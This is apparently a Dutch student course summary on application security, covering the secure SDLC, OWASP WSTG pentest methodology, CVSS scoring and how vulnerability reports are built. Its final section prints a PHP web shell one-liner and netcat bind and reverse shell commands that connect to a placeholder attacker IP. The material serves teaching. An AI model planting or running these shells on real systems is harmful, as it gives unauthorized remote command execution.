---
title: Application Security — SDLC, testmethode en rapportering
course: Application Security
---
# Application Security — SDLC, methodologie en rapportering (5/1)

**Examen:** 70% theorie via **Canvas-quiz** op basis van de cursusdocumenten (slides en cursusteksten), 30% de pentesting-opdracht (ShopMore). De exacte vorm staat niet op Canvas, dus leer de begrippen en voorbeelden goed.

## Doel van de cursus
Welke kwetsbaarheden kunnen applicaties hebben (**OWASP Top 10**), hoe test je ze (labs en tools) en hoe **rapporteer** je ze aan developers en aan niet-technische mensen. Met AI is het makkelijker dan ooit om apps te bouwen, maar **security blijft prioriteit** (gestolen data, verstoorde werking, overname van systemen).

## SDLC: security in elke fase
SDLC = Software Development Life Cycle. Security hoort in **alle** fases (zie OWASP WSTG).

| Fase | Doel | Voorbeelden |
|---|---|---|
| **Before development** | Basis leggen | Security awareness en training, security policies/standards (bv. OWASP Secure Coding Practices), keuze van tools (SAST/DAST/dependency scanners), threat intelligence |
| **Definition & Design** | **Security by design** | **Threat modeling** (STRIDE, DFD's), security requirements (TLS 1.3, MFA, RBAC), architectural risk analysis (dataflows, trust boundaries), **privacy by design** (dataminimalisatie, pseudonimisering, DPIA, GDPR) |
| **Development** | Veilig coderen en testen | Secure coding (input validatie, geen hardcoded secrets, **prepared statements**), **SAST** (code scannen), **SCA** (open-source dependencies op bekende CVE's), peer code reviews, secrets management (vaults) |
| **Deployment** | Veilige uitrol | **IaC-scanning**, configuration hardening (geen default credentials, secure headers, TLS), **DAST** (pentest tegen draaiende app), CI/CD-pipeline security (signed artifacts, least privilege), zero trust |
| **Maintenance** | Blijven monitoren | Patch management en vulnerability scanning, **RASP/WAF**, monitoring en logging (SIEM), incident response, bug bounty / responsible disclosure, threat hunting |

- **SAST** = statisch, de code analyseren. **DAST** = dynamisch, de draaiende applicatie testen. **SCA** = bibliotheken van derden controleren.

## Pentest-methodologie: OWASP WSTG
Niet "op goed geluk" of "als kippen zonder kop" testen: volg een **beproefde methodologie** (OWASP Web Security Testing Guide) en ga alles langs wat getest kan worden.
- **Passive testing (information gathering)**: de app gebruiken als gewone gebruiker, HTTP-requests en responses bekijken, type en versie van webserver/database achterhalen.
- **Active testing** (categorieën):
  1. Configuration and Deployment Management (hoe is de server geconfigureerd?)
  2. Identity Management (registratie, reset password, rollen)
  3. Authentication (login, remember me)
  4. Authorization (juiste toegang, privilege escalation)
  5. Session Management (cookie-attributen, sessievariabelen)
  6. Input Validation (SQL injection, XSS, ...)
  7. Error Handling (foutcodes, stack traces)
  8. Weak Cryptography (versleuteling van wachtwoorden en transport)
  9. Business Logic (logische fouten in de werking)
  10. Client-side (DOM-based XSS, browser storage)
  11. API Testing

## Vulnerability, threat of exploit?
- **Vulnerability** = zwakke plek (open deur). **Threat** = potentieel gevaar (de vijand of actor die misbruik maakt). **Exploit** = methode of techniek die de zwakke plek uitbuit.
- Kasteel-analogie: lage muur = vulnerability, vijandig leger = threat, de ladder om over de muur te klimmen = exploit.

## Waarom kwetsbaarheden rapporteren?
Samen verdedigen (iedereen op de hoogte), exploitatie voorkomen, **regelgeving** (datalekken voorkomen), security posture verbeteren (trends, betere controles).

## CVSS (Common Vulnerability Scoring System)
- Open framework dat de **ernst** (severity) uitdrukt van **0 tot 10**. Het is **geen risicomaat**.
- Drie soorten metrics: **Baseline** (eigenschappen van de kwetsbaarheid zelf), **Temporal** (verandert in de tijd, bv. beschikbaarheid van exploits) en **Environmental** (specifiek voor jouw omgeving).
- Baseline-metrics: **Attack Vector** (AV: Network/Adjacent/Local/Physical), **Attack Complexity** (AC: Low/High), **Privileges Required** (PR), **User Interaction** (UI), **Scope** (S: Unchanged/Changed) en de impact op **Confidentiality, Integrity, Availability** (C/I/A).
- Kan als **vector string**: `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:L/I:L/A:L`. Je rekent het niet met de hand uit, je gebruikt een **CVSS-calculator**.
- **NVD (National Vulnerability Database)** van NIST geeft CVSS-scores voor bijna alle gekende kwetsbaarheden. Elk heeft een **CVE-nummer**.
- Alternatief: **OWASP Risk Rating Methodology**.
- Beoordelen: ernst en impact evalueren, **remediaties aanbevelen en prioriteren**.

## Anatomie van een kwetsbaarheidsrapport
1. **Executive Summary** (voor niet-technische lezers)
2. **List of Findings**
3. **Recommendations**
4. **Scoping** (lijst van assets binnen scope)
5. **Methodology**
6. **Findings**, elk met: **Severity/Risk rating**, **Description**, **Proof of Concept / Steps for Reproduction**, **Impact/Risk**, **Recommendation/Mitigation**.
- Geautomatiseerde rapportagetools: **Dradis, Faraday, PwnDoc**.

## Gaining remote access
Als een aanvaller een kwetsbaarheid vindt, is de volgende stap vaak **toegang op afstand** tot de machine.
- **Web shell**: script dat op de webserver geüpload of geïnjecteerd wordt en via de browser commando's uitvoert. Voorbeeld PHP: `<?php system($_GET['cmd']);?>`.
- **Bind shell**: opent een **luisterende poort op het doelwit**, de aanvaller **verbindt ernaartoe**. Voorbeeld: `nc -lvp 1337 -e /bin/bash` (`l` = listen, `v` = verbose, `p` = poort, `e` = commando uitvoeren na verbinding), verbinden met `nc <ip> 1337`.
- **Reverse shell**: de **aanvaller luistert** (`nc -lvp 1337`), het **doelwit verbindt naar buiten** (`nc <aanvaller-ip> 1337 -e /bin/bash`).
- **Waarom reverse shell?** Firewalls blokkeren meestal **inkomende** verbindingen en NAT verhindert een directe route, terwijl **uitgaande** verbindingen vaak wel toegelaten zijn (updates, externe API's). Een bind shell op poort 80/443 valt snel op omdat de webserver dan niet meer werkt.
